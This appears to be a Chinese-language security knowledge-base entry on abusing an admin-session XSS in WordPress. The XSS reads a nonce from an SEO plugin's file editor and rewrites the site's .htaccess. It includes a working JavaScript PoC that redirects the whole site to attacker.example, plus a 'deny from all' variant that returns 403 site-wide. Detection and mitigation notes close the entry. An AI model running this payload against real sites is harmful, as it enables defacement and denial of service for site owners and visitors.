---
id: web-generic-xss-wordpress-seo-plugin-file-editor-htaccess-rewrite
title: WordPress 后台 XSS 经某 SEO 插件 file-editor 改 .htaccess：整站 mod_rewrite Redirect 到黑页，或写 deny from all 让全站返回 403
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-seo-plugin-file-editor-htaccess-rewrite-xss
tags:
- xss
- wordpress
- htaccess
- file-editor
- seo-plugin
- redirect
- nonce
- wp-admin
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:17:41+08:00'
  notes: 已对照原文核对：SEO 插件工具页 file-editor 读 nonce、POST htaccessnew 改写 .htaccess（Redirect 全站跳转 / deny from all 全站 403）的 PoC 与原文一致；插件品牌名与作者域名已匿名化，page 参数名等技术标识保留。
url: /docs/web/generic/xss/web-generic-xss-wordpress-seo-plugin-file-editor-htaccess-rewrite/
draft: false
kb_aliases:
- WordPress .htaccess 修改 XSS
- SEO 插件 file-editor
- file-editor htaccess
- 整站跳转 黑页
- deny from all 全站 403
---

## 一句话结论

WordPress 后台装某 SEO 插件后，其工具页自带 `.htaccess` 文件编辑器（`wp-admin/admin.php?page=wpseo_tools&tool=file-editor`）；后台 XSS 从该页读出 `_wpnonce`，POST `_wpnonce=...&htaccessnew=<新 .htaccess 内容>&submithtaccess=Save+changes+to+.htaccess` 即可改写站点根目录 `.htaccess`：写入 `Redirect` 让整站跳到攻击者页面（挂黑页），或写入 `deny from all` 让整站返回 403 锁定。

## 原理

- **工具入口**：某 SEO 插件在 `wp-admin/admin.php?page=wpseo_tools&tool=file-editor` 提供直接编辑 `.htaccess` 的界面（原文称其“可以修改整站根目录的 .htaccess 文件”）。
- **同源 XSS 读 nonce**：XSS 在 wp-admin 同源；GET 该页后用 `a.responseText.match(/nonce" value="([^"]*?)"/g)[1].match(/\w+/g)[2]` 取 nonce。
- **POST 写 .htaccess**：`_wpnonce=<nonce>&htaccessnew=<urlencode 的新内容>&submithtaccess=Save+changes+to+.htaccess`。
- **效果 1（整站 Redirect）**：
  ```apache
  # BEGIN WordPress
  <IfModule mod_rewrite.c>
  Redirect /wordpress4.8 https://attacker.example
  </IfModule>
  # END WordPress
  ```
  → 访问站点即被重定向到攻击者页（原文示例即 redirect 到作者站点）。
- **效果 2（整站 403）**：`htaccessnew` 设为 `deny from all` → 整站返回 403，用户无法访问（原文：“甚至如果想要使整个站出错…”）。
- 原文 payload 为 URL 编码串（`%23%20BEGIN%20WordPress%0A...`），解码后即上面的配置文本。

## 触发条件

- WordPress 装了提供 `.htaccess` 编辑器的 SEO 插件（原文环境该插件 v5.1，工具页 `page=wpseo_tools&tool=file-editor` 可访问）。
- wp-admin 同源 XSS 在管理员会话执行（原文为后台反射型 XSS）。
- 站点为 Apache，且 `AllowOverride` 允许 `.htaccess` 生效。
- 攻击者能读 nonce；知道站点根 URL 前缀（如 `/wordpress4.8`）以写 Redirect 源路径。

## 利用步骤

1. wp-admin 同源 XSS 执行。
2. `url = location.href.split('wp-admin')[0]`，GET `url + 'wp-admin/admin.php?page=wpseo_tools&tool=file-editor'`。
3. 从响应匹配 nonce。
4. POST `_wpnonce=<nonce>&htaccessnew=<urlencode 后的新 .htaccess>&submithtaccess=Save+changes+to+.htaccess`。
5. 验证：访问站点被 Redirect 到攻击者页；或整站 403（`deny from all`）。
6. （原文未提恢复手段；改回原 `.htaccess` 才能复原。）

## PoC

```javascript
url = window.location.href;
url = url.split('wp-admin')[0];
p = 'wp-admin/admin.php?';
q = 'page=wpseo_tools&tool=file-editor';
s = "%23%20BEGIN%20WordPress%0A%3CIfModule%20mod_rewrite.c%3E%0ARedirect%20%2fwordpress4.8%20https%3A%2f%2fattacker.example%0A%3C%2fIfModule%3E%0A%23%20END%20WordPress";

a = new XMLHttpRequest();
a.open('GET', url+p+q, 0);
a.send();

ss = '_wpnonce=' + a.responseText.match(/nonce" value="([^"]*?)"/g)[1].match(/\w+/g)[2] +
'&htaccessnew=' + s + '&submithtaccess=Save+changes+to+.htaccess';

b = new XMLHttpRequest();
b.open('POST', url+p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send(ss);
```

```apache
# 解码 s 后的 .htaccess 内容
# BEGIN WordPress
<IfModule mod_rewrite.c>
Redirect /wordpress4.8 https://attacker.example
</IfModule>
# END WordPress
```

## 变体与关联

- 变体：`htaccessnew=deny from all` → 整站 403；也可写 `RewriteRule` 指向其它页面、加 `php_value auto_prepend_file` 等（按 AllowOverride 限制）。
- 相关：[[web-generic-xss-wordpress-plugin-editor-backdoor-plugin-activate]]、[[web-generic-xss-wordpress-referrers-rangeend-rangestart-reflected-cve-2017-10991]]、[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]。
- 边界：非 Apache 或 `AllowOverride` 禁止 `.htaccess` 时不生效；插件该工具不可用时失败；“整站 redirect”只在本节所述 XSS 管理员会话可用。

## 检测与防御

- 修复：限制后台 `.htaccess` 编辑功能；`DISALLOW_FILE_EDIT` 不影响此工具，需禁用插件或移除权限；修复 XSS 根因。
- 检测：`.htaccess` 文件完整性监控；`wpseo_tools&tool=file-editor` 的 POST；站点响应出现异常 301/403。
